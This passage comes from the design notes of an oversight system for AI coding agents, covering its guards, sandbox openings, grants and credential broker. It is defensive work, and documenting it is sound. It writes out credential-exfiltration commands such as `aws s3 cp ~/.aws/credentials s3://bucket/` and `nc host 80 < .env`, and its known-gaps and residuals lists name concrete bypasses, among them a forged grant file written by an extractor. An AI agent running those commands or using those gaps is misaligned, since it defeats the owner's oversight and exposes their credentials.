  writing option, a class or a mode. Such a refusal says what it read,
  that the program may be jhon, and the way out: write every word
  literally, or the owner runs the line (a project's own script run as
  `./scripts/test.sh mode "$MODE"` is refused for that reason). A bare
  name the shell finds on PATH (`vault grant --always`, `ls grant *.go`)
  is not read this way, and prose in an interpreter's code is free. Not
  read at all: words built at run time inside another language
  (`'--al'+'ways'`), a file or an input read at run time, and a program
  placed first on PATH by an earlier call. With the sandbox off the guards
  are a best effort for every owner's act, a mode, a grant for a while and
  an always grant alike; the sandbox mounts jhon's state read-only and is
  the boundary.
- **Known and open** (on main too, its own task): extractors and
  downloaders the guard does not read as writes into jhon's state (`unzip
  -d`, `bsdtar -x`, `cpio`, `7z x -o`, `patch`, `curl -o`, `wget -O`), by
  which a hand-written record under the right name is honoured (on main, a
  30-minute grant file with an expiry in year 9999); and a write through
  `<granted>/link/../x`, judged by its unresolved path.
- **Under Claude Code** the dialog is Claude Code's own and offers no
  scope: an ask in a project carries, on a line of its own, what the owner
  runs for always, for the classes that admit it (``always, until the owner
  revokes it: `jhon grant push --always` (push in this project)``, with
  `--root <project>` for another repository's, `jhon grant outside-write
  --always --folder <folder>` for a write outside), and names the classes
  that never are (`publish is never always: it is asked each time`). An ask
  of only those classes, or in a folder that is no project, carries none.
  The line is Claude Code's alone: pi's shell marks every call it has the
  guards judge with `"jhon_runtime": "pi"` (shell/CONTRACT.md), and its
  asks carry no such line, since pi's dialog shows the scopes itself and
  reads the ask's classes from its text.
- **The audit** reads an always grant from the grants' history as a grant
  until its revocation; an outside-write always keeps its folder there and
  never reads as the project's whole class.

## The mode and the grants open the sandbox (T273b)

With `sandbox.mode on`, for a Bash line that runs inside the sandbox (not a
line of network git, gh, docker or a deploy tool, which runs outside),
safety-guard reads the paths the line writes or removes. Each one the
sandbox keeps read-only, outside the session's working set and scratch, is
an opening: the folder opened is the nearest folder above the target that
exists, and nothing above it.

- **Covered** by the owner's outside-write grant of the session's project,
  his outside-write always for a folder that holds the target (below),
  his yes for the session (a folder in no repository) or his mode (yolo,
  super-yolo; a removal only by what passes destroy: super-yolo or a
  destroy grant), the line runs as `jhon sandbox run --also-write <folder>`
  for exactly those folders, with the note `note (not a refusal; the call
  ran): the sandbox opens <folders> for writing for this line only` and, for
  a mode, the record a mode pass leaves for `jhon audit`.
- **Not covered**, with the owner to ask (the top level of an interactive
  session): the `outside-write:` ask; the line carries the folders, so a yes
  runs it. The dialog and its scopes are T274's.
- **Not covered, with nobody to ask** (a sub-agent, print mode, bypass):
  refused, with the owner's commands, the narrowest first: `jhon grant
  outside-write --for 30m` in the project, `jhon settings set
  sandbox.allow_write <folders>,<folder>`, `jhon mode yolo`; and what the
  agent can do instead: write inside the working set, or to scratch.
- **A filter.** It reads the shell forms: redirects, `tee`, `touch`,
  `mkdir`, `truncate`, `sed`/`perl`/`ruby -i`, a local `rsync` destination,
  `dd of=`, `cp`/`mv`/`ln`/`install` destinations (and a `-t` folder), the
  files the write reader finds (`curl -o`, `go build -o`), and as removals
  `rm`, `rmdir`, `unlink`, `shred` and `mv`'s sources; a target resolved from
  the working folder, a `cd` before it, the line's own variables, `~` and
  `$HOME`. Everything else (an unresolved target, a write a program or an
  interpreter makes) is not predicted, and still fails in the sandbox with
  its note.
- **Never opened**: a folder the fence refuses (the home, a hidden folder,
  a PATH folder, Jhon's own files, a folder you cannot write yourself:
  `jhon sandbox --help`), and nothing for a target that has a hidden part
  below the folder that would open (`.pi/…`, `.claude/…`, `.mcp.json`, a
  dot file in a folder that is not hidden): the fence's own rule, applied
  to the target. The line then runs as before and the write fails in the
  sandbox with its note.
- Inside an opened folder (by `--also-write` or `sandbox.allow_write`), a
  repository top there (the folder, or a folder directly in it) keeps an
  existing `.claude`, `.pi` or `.mcp.json` read-only (a bind changes
  nothing on the disk). The sandbox does not create and remove entries in
  your repositories on each command, so a missing `.claude` or `.pi` is
  made only where the opened folder is a main checkout's top itself (not a
  linked worktree's, as for the project's own worktrees):
  - for a `sandbox.allow_write` folder, as for the project root (T250 B3):
    an empty read-only folder, made once by the first run and left in
    place, so later runs find it and nothing changes on the disk again
    (git does not track an empty folder);
  - for `--also-write`, one line: made for the run and removed again when
    it ends, if the run made it and it is still empty (a folder that
    existed, or holds anything, is never removed; a run on a terminal,
    which replaces itself with bubblewrap, makes none).
  A repository directly inside an opened folder gets no missing one made
  (a known gap, below). Inside a folder opened for one line, a repository
  top's git folder stays read-only too; with its existing runtime entries
  it is what pins that repository's folder in place for the run. A `sandbox.allow_write`
  repository keeps a writable `.git`: a one-line opening is the agent's
  request, the setting is the owner's standing act, and he delivers there.
- With the sandbox off nothing here changes. With the sandbox on, an unknown
  destroyer (`… | xargs rm`, `rm "$f"`) keeps its ask: the sandbox leaves
  the working set writable, so it does not contain that removal.

## A repository's git folder by principle (T273)

A write under `.git` is refused only where it changes what runs later
outside the agent's hands, or moves history without git; the rest of the
git folder is the agent's repository state, as the project is. Bash and the
file tools (Edit, Write, NotebookEdit) take the same rule. A path is judged
in two steps: first which git folder it lies in (the repository's own, a
linked worktree's `worktrees/<name>`, a submodule's `modules/<name>`, its
name one segment or more, nested submodules again), so a folder's name is
never read as one of git's entries; then the path relative to that folder,
with one rule from git's repository layout:

- What runs: `hooks/`; `config` and `config.worktree`, git's
  configuration (aliases, filters, hooksPath, sshCommand); `remotes/` and
  `branches/`, the older files that name remotes; `commondir`, `gitdir` and
  the `.git` entry itself, which point git at another git folder; the
  sequencer's instructions, `rebase-merge/`, `rebase-apply/` and
  `sequencer/`, whose todo can hold `exec` lines a later `git rebase
  --continue` runs.
- History: `HEAD`, `refs/` and `packed-refs` written by hand (git's own
  update runs the merge gate, a file write goes around it), and `shallow`
  and `info/grafts`, which change the commits git sees. This covers the
  remote-tracking refs a change's base is read from, written by hand
  (`.git/refs/remotes/origin/main`, `origin/HEAD`, or `packed-refs` edited
  after `git pack-refs`, which alone moves no ref); git's own writes of them
  are route-guard's merge gate's (T318, docs/ldd.md).
- A removal besides: a git folder itself (the repository's, a linked
  worktree's `worktrees/` and `worktrees/<name>`, anything under
  `modules/`, whose folders the guard cannot tell apart), and `objects/`,
  `logs/` and `lfs/` of a git folder.

Everything else takes content: `info/exclude`, `info/attributes`, a
temporary index or a lock, the index, `FETCH_HEAD`, `ORIG_HEAD`,
`description`, and a file under `objects/` or `logs/`. Content is what a
redirect, tee, a truncation, an in-place editor, the Edit and Write tools
or code that opens the file writes. A write to a path that already is a
link when the line is judged is judged by where the link leads (followed
by hand, so a link to a hook that does not exist yet counts), as is one
through a link the line made itself. A program that can place an entry
it did not create (`ln`; `mv`; `cp` keeping links, hard-linking or
copying a tree: `-P`, `-d`, `-a`, `-r`, `-R`, `-l`, `-s`,
`--no-dereference`, `--preserve=links|all`, `--archive`, `--recursive`,
`--link`, `--symbolic-link`; `rsync`) is refused anywhere under a git
folder, as before T273: the entry it places can be a link that leads a
later write, or git itself, to a hook or the configuration. Write the
content with a redirect, tee or the Edit tool instead. Each refusal names the git command that
does it instead (`git config <key> <value>`, judged key by key;
`git update-ref`, `git branch`, `git switch`; `git rebase --continue`;
`git worktree remove|prune`, `git submodule deinit`), or that a hook is the
owner's to install. A shell glob is read wide (`.git/*` can reach a hook,
`.g*` can be `.git`). Inline code that expands globs reaches a git folder
by its plainest instance (`.git*`), or when its glob can match `.git` and a
`.git` lies where it would match: a regular expression's `.*?` in code run
in a folder that holds no `.git` is no path to one. Nothing in `.hg` or
`.svn` is written, and their names are read as `.git`'s is: wide in a
shell word, by reach in code that expands globs (`.h*/hgrc` is refused
where a `.hg` lies, and passes where none does; `.hg/hgrc` counts
anywhere).

Measured (rule-2 counts since 2026-11-01): of 6 VCS-directory stops, 1
passed already, 4 pass now (a line added to `info/exclude`, a temporary
index removed, two python edits of tests and docs whose regular
expressions read as globs) and 1 stays (a write of a project's
`.claude/settings.json`, S10).

## A sub-agent's wait loop (T273)

An `until` or `while` loop that sleeps with no `timeout` around it is
refused to a sub-agent where nothing ends it with the agent: a sub-agent
that ends or is stopped would leave it sleeping. A pi child ends every
bash command it started (its process group, the programs the command
started included) when it exits or receives SIGTERM, which is how its
parent stops it, and says how in the environment the guards it runs
inherit, never a command's: `JHON_LINES_END_WITH_AGENT=sandbox` when its
commands run in the sandbox, `foreground` with it off. In the sandbox
everything a line starts ends with `jhon sandbox run`, which ends when the
process that started it ends, killed or not, while bubblewrap's
`--die-with-parent` and PID namespace end the line with it: every loop
runs. With the sandbox off only the command's own process group ends with
the child, and only while the command runs, so the lift needs positive
proof, and anything else makes no claim: every loop the detector reports
must be located by the shell reader as a loop statement of the line, or
of the `-c` string of a shell it read (its name resolved to a static word,
quotes and escapes removed: `"nohup"`, `\nohup` and `'setsid'` are what
they spell), and run in the foreground (in no statement put in the
background, no coprocess, no process substitution). A loop in a string
given to `eval`, to a shell's input or here-string, to an interpreter, to
`script` or to any other program, a program named by a variable or a
substitution, and a line the reader cannot read stay refused, as at base,
with the fix: run it in the foreground with a bound, or start it with the
background-job tool (`bash_background`). A Claude Code sub-agent
keeps the refusal: nothing proves its commands end with it. Measured: 11
stops, all pi sub-agents, all in the foreground of their command.

## Known gaps (T273)

- A removal whose target the guard cannot resolve stays refused in every
  mode, with the safe form (assign the `mktemp -d` folder first, on its
  own). A sandbox profile with the working set read-only would contain it,
  about 4 stops a month, only with the sandbox on; not built.
- The merge gate knows an agent's git by `JHON_AGENT`, and route-guard
  refuses a line that changes it (the env-change rule, 0 measured stops);
  taking the agent's identity from the sandbox instead was not built.
- A `git fetch` inside a longer line runs in the sandbox, with no SSH, and
  fails with the note to run it alone; a line of network git and readers
  is not run outside, as the readers would see `~/.ssh` there.
- The known limit of reach in code: a regular expression's token that is
  itself a dotted glob (`.*`, `(.*?)`), in code that expands globs and runs
  in a folder that holds a `.git`, `.hg` or `.svn`, can match that folder
  there and is refused. A token that starts otherwise (`a.*?b`) is never a
  path into one.
- A pi child killed with SIGKILL, with the sandbox off, leaves its
  commands running, a foreground wait loop too (nothing runs in it to end
  them); with the sandbox on, `jhon sandbox run` ends with it.
- Already at base, not fixed here: git's own file-writing options (`git
  diff` or `git log --output=`, `format-patch -o`, `archive -o`, `bundle
  create`, `config --file`) and archive extractors (`tar -C`, `unzip -d`)
  can write inside `.git`, hooks included; a path built at run time
  (`$(git rev-parse --git-dir)/…`, `$GIT_DIR/…`, `os.path.join`) is not
  read; a bare or separate git folder not named `.git` is not judged;
  `.git/objects/info/alternates` is free.
- Already at base, for every caller: `coproc while …; done` and
  `{ loop; } &` are not recognised as unbounded waits.
- With the sandbox on, `.git/hooks` and `.git/config` stay writable inside
  it (the project's git folder is part of the project), so the guard is
  the only filter for those.
- A pi session in no repository with the sandbox on runs its commands with
  no project (`jhon sandbox run --no-project`): the machine read-only as
  always, the credentials hidden, and only the scratch roots, the caches
  and `sandbox.allow_write` writable. Claude Code's wrap still refuses a
  session `jhon start` pinned to no project.
- T273b, with the sandbox on: an unknown destroyer keeps its ask (yolo and
  normal), because the sandbox leaves the working set writable.
- T273b: a repository directly inside an opened folder (a folder of
  repositories in `sandbox.allow_write`, or `--also-write` of one) gets no
  missing `.claude` or `.pi` made, so a line can create one there. What
  covers it: no folder opens for a predicted write to it, and `jhon
  start`'s check of the files a runtime runs outside the sandbox (T266)
  asks the owner when one appears in a root.
- T273b: a missing `.mcp.json` in a repository top inside an opened folder
  is not bound, as at the project root (an empty file there is no valid
  JSON), so a line can create one. What covers it: no folder opens for a
  predicted write to it, and `jhon start`'s check of the files a runtime
  runs outside the sandbox (T266) asks the owner when one appears in a
  root.
- T273b: the fence judges a folder by its path's parts, so a hidden file
  inside an opened folder (`~/work/.bashrc` in an opened `~/work`) is
  writable there: no folder opens for a predicted write to it, but a write
  the prediction does not see lands; and a repository a line makes with
  `git init` inside an opened folder has writable hooks.
- T273b: the folders opened for a line reach pi's `bash` only; a
  `bash_background` or `monitor` job runs as before, and its write outside
  fails in the sandbox with its note. A folder opened for a line is open
  for the whole line: a line that names one file there may write any file
  in that folder. A sub-agent's ask does not reach the owner yet (T274).

## Credentials by real reach (T271)

Credential contents are the owner's alone (S10): in every mode, for every
agent, a listed reader (`cat`, `head`, `grep`, `rg`, `jq`, `git show`,
`git diff`, `git grep`, … the programs of the read-only list below) whose
operand reaches a credentials file (`.env`, keys, `credentials.json`, and
anything in a home credentials folder such as `~/.ssh`) is refused, with
the fix: read the template (`.env.example`) instead, or the owner reads the
file himself. A word reaches one when it is a path that is one (by its
name, or a link's target), a `rev:path` naming one, or a shell glob or
brace operand whose expansion holds one (the shell expands it in its
folder and the reader reads each match; `**/` reaches any depth).

A selection glob (`rg -g`, `rg --iglob`, `grep --include`, `find -name` or
`-path` feeding a reader, a git pathspec with a wildcard) narrows a
recursion, so it counts only when it is credentials by name, decided with
no file: fill each `*` or `**` with nothing and with a plain word, each `?`
with a letter, each class with one of its members, each `{a,b}` with each
alternative, and ask whether the result is a credentials file by name
(templates excluded). `*.json` gives `word.json`: it is recursion and is
not judged, whatever the tree holds. `.env*`, `**/.env`, `*.pem` and
`id_rsa*` give a credentials name: such a glob is refused when a bounded
walk of its folder (tool data such as `.codegraph/` aside, first hit)
meets such a file that is not a template, or cannot finish. Globs such as
`cred*` and `id_*` give no credentials name, so they pass even where
`credentials.json` or `id_rsa` lies.

Never by spelling: a glob or pathspec that names files to leave them out
(`-g '!*.env'`, `--exclude`, find's `!` and `-not`, `':!*.env'`,
`':(exclude)…'`), a search that merely recurses into a folder and a
template are not judged. Any other program is judged by the next rule
(T287). The Grep and Glob tools keep their own reading
(secrets-guard, which walks an extension glob); a Grep glob starting with
`!` leaves files out there too.

## Credentials handed to any program (T287)

A credentials file is the owner's whatever program reads it (S10): in every
mode, for every agent, a word of any program that hands it one is refused,
with the fix. Under super-yolo, `aws s3 cp ~/.aws/credentials s3://bucket/`
had passed with a note, as its deploy ask and the class rule's unreadable
ask were covered, and aws runs outside the sandbox, so the file would have
left the machine. A word hands a file when it reaches one that is there (as
T271's rule reads it: by name, a link's target, a home credentials folder,
a shell glob that expands to one, find's `-name` feeding `-exec`), as the
word itself, an option's value (`--body=x`, `if=x`, or glued to a single
letter: `-d@x`, `-Tx`), an `@file` or `<file` (`@x`, `f=@x`, curl's
`f=@x;type=…` and `f=<x`), a `file://` or `fileb://` URL, a container
mount's source, or the file a simple command's input is, for any program
(`nc host 80 < .env`, `tr a b < .env`, `tee x < .env`). So `aws s3 cp`,
`curl -T`, `curl -d @…`, `scp`, `rsync`, `tar`, `cp`, `dd if=`, a script
(`python3 x.py .env`) and a program that may run a command in its words
(`watchexec -- sh -c 'cat .env'`) are refused with the file. The refusal
names the program and its word once (`aws <file>`).

A container mount whose source is a credentials file or a home
credentials folder (`docker run|create`, `docker compose run`, podman,
nerdctl: `-v src:dst[:opts]`, spaced, glued or after `=`, `--volume`,
`--mount type=bind,source=…|src=…`) is refused the same way, as docker
runs outside the sandbox and the container reads what is mounted; the fix
names the alternative: run the cloud tool itself on a line of its own, or
give the container what it needs with `--env-file`. A named volume and a
mount of an ordinary file are not judged. Measured first (L69): 154 of the
owner's docker run lines since 2026-11-01 mount something, none of them a
credentials file or a home credentials folder.

The command lines a program runs besides itself are judged as `sh -c`'s
string is (judgeScript): what ssh, scp or sftp runs on this machine
(`-o ProxyCommand=`, `LocalCommand`, `KnownHostsCommand`) and the remote
shell rsync runs (`-e`, `--rsh`); the connection itself stays the line's
own remote ask.

A credential used as one keeps working: a program's own option for it
(`ssh -i`, `-F` and `-o IdentityFile=`, `scp -i`, `rsync -e 'ssh -i …'`,
git's `core.sshCommand`, `ssh-keygen -f`, `curl --cert` and `--key`,
`openssl -key`, `-CAfile` and `-CApath`, `kubectl --kubeconfig`,
`gcloud --key-file`, any `--env-file`, `python -m dotenv -f <file> run …`,
`dotenv -f`), `ssh-add`, `gpg --import`, `gh ssh-key add`; openssl's
certificate operations (`openssl x509 -in ca.pem`, `openssl verify
-CAfile ca.pem server.pem`, whose operands are certificates) and sops
encrypting a file (`sops -e`); `openssl rsa -in a.key` and `sops -d` stay
refused. So does a program that never reads its operands' bytes (`ls`,
`wc`, `stat`, `chmod`, `ln`, `mv`, `rm`, `find`, `source`; their input
still counts), git (whose reads of a credentials file T271's rule judges:
`git show`, `git diff`, `git grep`), a word that names no file (`rg
credentials src`), a missing file, a template, and an exclusion
(`--exclude`, `--ignore`, `!…`, zip's `-x` list); a quoted glob is the
program's own pattern and is not expanded. Measured before building on the
owner's Bash lines since 2026-11-01 (143,825 lines, 3,184 that may name a
credentials file, replayed in super-yolo with the files that exist there
mirrored empty): 13 change, all true: 5 `sed` reads of a project's `.env`
that passed, 4 probes of Jhon's own verifiers that now name the file
instead of a note, 4 already refused; no `ssh -i`, `scp -i` or
`sshCommand` line changes. Replayed again after the adversarial round
(144,634 lines; 3,624 that may name a credentials file, run ssh with a
command option, rsync with `-e` or mount into a container): 20 change, the
13 above and 7 of Jhon's own probes whose ProxyCommand runs `rm -r ~`
through python; no `ssh -i`, `scp -i`, `rsync -e` or `sshCommand` line.

Residuals, not judged:

- the input of a compound command (`{ …; } < .env`, `while read l; …;
  done < .env`, `exec 3< .env`), `$(< .env)` and a process substitution's
  file;
- a use that prints what it was given (`docker run --env-file .env alpine
  env`, `dotenv -e .env -- printenv`): the file is used as one, and what
  the program prints is not read;
- a recursion over a folder that holds a credentials file (`tar czf a.tgz
  .`, `rsync -a . host:`, `docker run -v .:/app`): the folder is the word;
- a word the guard cannot see: what `xargs` or `find -exec` gets from
  input it cannot read (`ls | xargs curl -T`), an input of xargs's that
  holds a quote or a backslash (without `-0` or `-d`, xargs removes them),
  and the output of an `echo` whose text holds a backslash (bash's `echo
  -e` or `xpg_echo`, zsh's and dash's echo each read its escapes their own
  way: `\0055` is `-` to bash), which counts as text the guard lost (T300
  L166);
- a hard link to a credentials file the owner already had under another
  name (the link's name is what the word names);
- a file a variable names outside the home's credentials folders
  (`$AWS_SHARED_CREDENTIALS_FILE`) is judged by its name only; with the
  sandbox on, the work sandbox hides that file and unsets the clouds'
  credential variables (README, the sandbox).

## A program jhon runs for the line (T292)

A wrapper's program is judged as the line it is (`env`, `nice`,
`timeout`, `sh -c`, `xargs`, `jhon mutate --`), and so is a program one of
Jhon's own commands runs for the agent's line: the program after `--` of
`jhon sandbox run` (with `--profile unsandboxed` it runs outside the
sandbox, and on 1e00a2a it passed with no ask whatever ran there) and of
`jhon sandbox enter`, the sandbox's own last step, which runs its program
wherever `/` is read-only, so inside the sandbox; and the program
`JHON_PI` (for `jhon start pi`) or `JHON_CLAUDE` (for any other
`jhon start`) names when the line sets it, in front, through `env` or by
an earlier `export`, given the start's words (`JHON_CLAUDE`'s after
`--agent jhon-orchestrator --plugin-dir <plugin>`). The line inside gets
the asks and refusals it gets written alone, in every mode and for every
caller, however jhon is spelt (its path, `command`, `env`, a variable, a
run inside a run, a script behind it), and a value the guard cannot read
is judged as that command word is. A folder `jhon sandbox run` opens
writable (`--also-write`, `--project`) is judged as a write into it: a
credentials folder and Jhon's own state are refused. The runtimes' own
wrap (Claude Code's `jhon sandbox run --project … --profile work --`,
pi's on its own side) is not the agent's line: the hook judges the
agent's line once. A start that sets neither variable, `jhon sandbox
profile` (it prints a profile), `jhon executions run` (the project's
configured test commands) and `jhon hook …` keep their verdicts. A word
in jhon's own place that the shell rewrites before jhon reads it (a glob
such as `-[-]`, a brace, a substitution, a variable), and any word before
`--` that is no literal option of `sandbox run` or `enter` or a literal
value of one, may become `--`, an option or nothing: what follows it,
and what follows each later `--` and each later word the shell rewrites
(`$E $(echo --)`, `$(echo unsandboxed) -[-]`, T295), is judged as the
program on the strict side (the CLI itself runs nothing on a word it does
not take), and so is such a word among the args of a `jhon start` whose
program the line names.

A Claude Code Monitor call's `command` is a shell line that Claude Code
sends to the hooks that take Bash: every guard that judges a Bash line
(safety-guard, inspect-guard, framework-guard, scope-guard, route-guard)
judges it the same way, alone and inside `jhon hook pre-tool`; a Monitor
with no command (a feed) runs nothing and is not judged, and a sub-agent's
wait loop in a Monitor that ends at its own `timeout_ms` (not persistent)
is bounded, as `timeout 600 sh -c '<loop>'` is. pi has no Monitor tool.
## The bridge's calls (T286)

With `sandbox.deploy_tools` set, a deploy tool a script calls inside the
sandbox goes through Jhon's bridge (README, the sandbox), which judges the
call before its tool runs:

- by the same safety-guard as a Bash line, the call written as its own line
  (`aws s3 rm s3://b/x --recursive`), with the mode and grants of the run's
  own project (the one the run was started for), wherever the call was made:
  a call made in another folder is judged as `cd <that folder> && <the
  call>` from the run's folder, as the hook judges such a line, so a script
  that cds into another repository of the owner's lends itself nothing of
  that repository's mode (L100 B3); where nobody can be asked: what that line would be
  asked is refused with the grant that covers it (`jhon grant deploy`), as a
  sub-agent's line is; a mode that covers it lets it run, with the mode's
  note at the run's end and in the mode's record;
- one judgement, not two: a call the agent's line itself writes, word for
  word (bare or quoted words the shell passes as written, by the tool's name
  or its absolute path, not behind a variable, a wrapper or a script), is
  not asked or refused again when pre-tool judged that line for this run. The
  hook leaves its judgement (the line, its folder, ask or allow) in
  `bridge-lines/` in Jhon's state folder, where no sandboxed command can
  write and the guards refuse an agent as they refuse a grant; the run of
  that very line in that folder takes it once, within 30 minutes. A
  script's call whose words the line does not write is judged in full;
- in every mode, whatever the line's judgement: an argument that reaches a
  credentials file, or the file a cloud tool's `*_FILE` variable names
  (`AWS_CONFIG_FILE` and its kin), is refused, and so is anything
  safety-guard refuses in every mode.

### The credentials broker (T286 S3a, S3b)

A call of `aws`, `cdk` or `sam` through the bridge gets the owner's AWS
credentials. The script's own process never gets them in its environment,
its home or its sandbox. The tool the bridge starts gets them, and so does
any program that tool runs: for `aws` those come from a trusted PATH with a
private home; for `cdk` and `sam` they include the project's own code
(cdk.json's `app`, the build `sam sync` runs), which can write a value into the project or
send it over the network, which the sandbox leaves open (the worst case
below). Every bridged call's bubblewrap starts outside the sandbox with a
fixed environment of the run's own; the call's variables are given only
inside its sandbox, so no variable of the script's reaches a process outside
(L100 B1).

- **Which profiles:** only those the owner lists in `sandbox.deploy_profiles`
  (empty by default, the owner's choice, L92). With none listed nothing is
  handed: the calls run without credentials, as before the broker, and the
  note says how to list one. A call of a profile not listed is refused with
  the command that lists it (`jhon settings set sandbox.deploy_profiles
  <the list plus that profile>`), which the owner runs: the setting is read
  outside the sandbox, and inside it Jhon's settings are read-only, so a
  sandboxed line cannot list one (an agent's `jhon settings set sandbox.*`
  is not refused by the guards today; with the sandbox off it would land,
  T293). `jhon doctor` says when deploy tools are set and no profile is.
- **What enters the call's sandbox:** a generated AWS config (one section per
  listed profile the owner's config and shared credentials file name, holding only
  its region and `credential_process = <jhon> sandbox credentials --socket
  <the call's socket> <profile>`) and an empty shared credentials file, in a
  folder of that call's alone, shown read-only; the tool's environment
  points `AWS_CONFIG_FILE` and `AWS_SHARED_CREDENTIALS_FILE` at them. The
  owner's own files stay hidden there as in the script's sandbox (T287).
- **Where the credentials come from:** outside the sandbox, the owner's own
  AWS CLI (`aws configure export-credentials --profile <p> --format
  process`) in the owner's environment, with a PATH no sandboxed command
  may change, so SSO refresh, assume-role and the login caches stay outside.
  They are fetched when the tool first asks for them (a call that needs
  none, `aws --version`, asks for none), kept in the run's memory, never
  written to disk, a log or the audit, fetched again within 5 minutes of
  their expiry and dropped when the run ends. Of the owner's shared
  credentials file only the section headers are read, line by line; nothing
  the owner's CLI prints goes into a refusal.
- **What the tool prints of them:** everything the brokered tool writes to
  stdout and stderr passes through a scanner in the run that replaces any
  value it handed that call (the access key id, the secret, the session
  token), as it is, base64-encoded (both alphabets, padded or not) or
  URL-encoded, with `[jhon: a credential the bridge handed was removed]`,
  wherever it falls, across writes; other bytes are unchanged and in order,
  and only a possible start of a value is held back, never longer than the
  longest value. The note counts the values removed. Only those exact forms
  of the tool's own stdout and stderr: a value hex-encoded, reshaped, written
  to a file or sent over the network is not caught. Measured: 489 MiB/s in
  32 KiB writes in a unit test; 100 MiB of a tool's stdout through the
  bridge took 0.35–0.44 s scanned against 0.26–0.29 s unscanned.
- **Who gets them:** the call's socket answers only a process of that call's
  own sandbox (the same check as the bridge's caller: the user, its pidfd,
  descent from that call's bubblewrap, a PID namespace not the run's), only
  for the profile the call was started with (its `--profile`, else for
  `cdk` the `profile` its folder's `cdk.json` or its home's `.cdk.json`
  names, which cdk takes over `AWS_PROFILE`, else the script's
  `AWS_PROFILE`, else `default`); anything else gets none, and the
  refusal is in the note and the audit. The script's sandbox never shows a
  call's folder or socket, and the run's own socket hands no credentials.
- **A permanent key** (no session token) is exchanged outside for a one-hour
  session (`aws sts get-session-token --duration-seconds 3600`); only the
  session enters. Its cost: an IAM call that needs MFA fails with that
  session. When the exchange fails the tool's credential_process gets the
  reason and the fix, and the key never enters.
- **A brokered `aws`'s environment** is an allowlist (L100 B2): PATH is the
  trusted one (the run's, less every folder a sandboxed command may change),
  HOME a private empty folder of the call's (so no alias file, user site or
  `.pth` of the script's), `PYTHONNOUSERSITE=1`, `AWS_PAGER` empty; of the
  script's variables only the locale (`LANG`, `LC_*`), `TERM`, `TZ`,
  `COLUMNS`, `LINES`, `NO_COLOR` and the `AWS_*` ones below are kept, every
  other one dropped and named in the note. A brokered `cdk` or `sam` keeps
  the script's environment less the list below: they run the project's own
  code by design.
- **What such a call runs without, or is refused for:** of the script's
  `AWS_*`, `CDK_*` and `SAM_*` variables only `AWS_PROFILE`,
  `AWS_DEFAULT_PROFILE`, `AWS_REGION`, `AWS_DEFAULT_REGION`,
  `AWS_DEFAULT_OUTPUT`, `AWS_RETRY_MODE`, `AWS_MAX_ATTEMPTS`,
  `AWS_EC2_METADATA_DISABLED`, `AWS_STS_REGIONAL_ENDPOINTS`,
  `AWS_SDK_LOAD_CONFIG`, `AWS_NODEJS_CONNECTION_REUSE_ENABLED`,
  `AWS_CLI_FILE_ENCODING`, `CDK_DEFAULT_ACCOUNT`, `CDK_DEFAULT_REGION`,
  `CDK_DISABLE_VERSION_CHECK` and `SAM_CLI_TELEMETRY` are kept (an
  allowlist; the CDK ones checked against the installed cdk's source,
  aws-cdk 2.1149.0, which reads every `CDK_<OPTION>` variable as that
  option: none of the three kept names one of its options, so `CDK_APP`,
  `CDK_PLUGIN`, `CDK_PROFILE`, `CDK_PROXY`, `CDK_CA_BUNDLE_PATH` and the
  rest are dropped; the SAM one from its documentation, as sam is not
  installed here); `AWS_PAGER` is empty and
  `AWS_CLI_AUTO_PROMPT` off; every other one is dropped, and so are the
  proxies, the CA variables and what would put the script's code into the
  tool's process (`LD_*`, `PYTHON*`, `NODE_*`, `PERL5*`, `RUBY*`,
  `JAVA_TOOL_OPTIONS`, `BASH_ENV`, `ENV`, `PAGER`, `EDITOR`, `VISUAL`),
  each named in the note (the ones a brokered `aws` only does not get by
  its allowlist, such as `PWD` or `TMPDIR`, are named as not passed);
  `--endpoint-url`, `--ca-bundle` and `--no-verify-ssl` are refused, and
  so is any word that is a prefix of one of them (the CLI takes an
  unambiguous prefix as the option: `--endpoint`, `--no-verify`, `--ca-b`).
  Abbreviated global options are refused for a brokered call (L104): the
  CLI's main parser reads a word that is a proper prefix of one of its
  global options as that option wherever it stands (`aws sts --out json
  assume-role` is `sts assume-role`), so such a word, before the service,
  between the service and the operation or after the operation, is refused
  with the fix to write the option in full (`write --output in full`; one
  that abbreviates several, which the CLI refuses as ambiguous, names
  them). The global options are the installed CLI's own (aws-cli 2.37.9,
  `awscli/data/cli.json` and `--version`); its data has no operation
  parameter that is a proper prefix of one (the CLI renames such a
  parameter, as `sns subscribe`'s `--notification-endpoint`), so the rule
  refuses no operation's own option. An option before the operation that is
  none of the global options, or a `--` there, is refused too: the bridge
  cannot tell which call it is (fix: write it after the operation; `aws ecs
  --cluster=c describe-tasks`, which the CLI takes, is among them). An
  abbreviated `--profile` (fix: write --profile in full) and `--profile`
  given twice (the CLI would take the last) are refused. Calls that print or
  mint credentials, tokens, passwords, key material or signed URLs are
  refused by a deny list built from the installed CLI's data by name and by
  output shape on the day it was read (aws-cli 2.37.9, 2026-11-29): it can
  miss a call, and a call AWS adds later is not on it until the list is read
  again. It holds 220 entries: botocore operations (`sts assume-role*`,
  `assume-root`, `get-session-token`, `sso get-role-credentials`, `s3api
  create-session`, `s3control get-data-access`, `deadline
  assume-*-role-for-*`, `ecr get-authorization-token`, `kms
  generate-data-key*`, `cognito-idp initiate-auth`, `sso-oidc
  register-client` and `create-token*`, the pre-signed URLs, `ec2
  create-key-pair`, `iot create-keys-and-certificate` and
  `create-provisioning-claim`, `location create-key`, `acm
  export-certificate`, `apigateway create-api-key` and `get-api-key(s)
  --include-value(s)`, …) and the CLI's own commands (`configure
  export-credentials`, `configure mfa-login`, `login`, `sso login`, `ecr
  get-login-password`, `eks get-token`, `rds generate-db-auth-token`, `dsql
  generate-db-connect-*-auth-token`, `codeartifact login`, `codecommit
  credential-helper`, `deploy register`, `s3 presign`, `iam
  create-virtual-mfa-device`), after any global option; `cdk bootstrap
  --trust`, `--trust-for-lookup` and `--template`; `sam pipeline bootstrap`
  and `sam pipeline init --bootstrap`; the cdk and sam ones read past their
  global options (below). KMS's data
  keys made without their plaintext are on it too, as one `kms decrypt`
  turns them into what `generate-data-key` prints; `kms decrypt` itself
  passes, a read of the account's stored values. The account's stored values
  (Secrets Manager, SSM parameters, D5) pass as on a line of their own. A
  script that sets AWS credentials of its own (a local endpoint's test key)
  gets none of the owner's, and its call runs as before.
- **How the deny list was read** (L104; repeat it when the CLI changes):
  for each service of the installed CLI's
  `awscli/botocore/data/<service>/<newest>/service-2.json`, walk every
  operation's output shape (structures, lists and maps) and flag a member
  whose own name is credential material: `SecretAccessKey`, `SessionToken`;
  `PrivateKey`, `KeyMaterial`; client and shared secrets; participant,
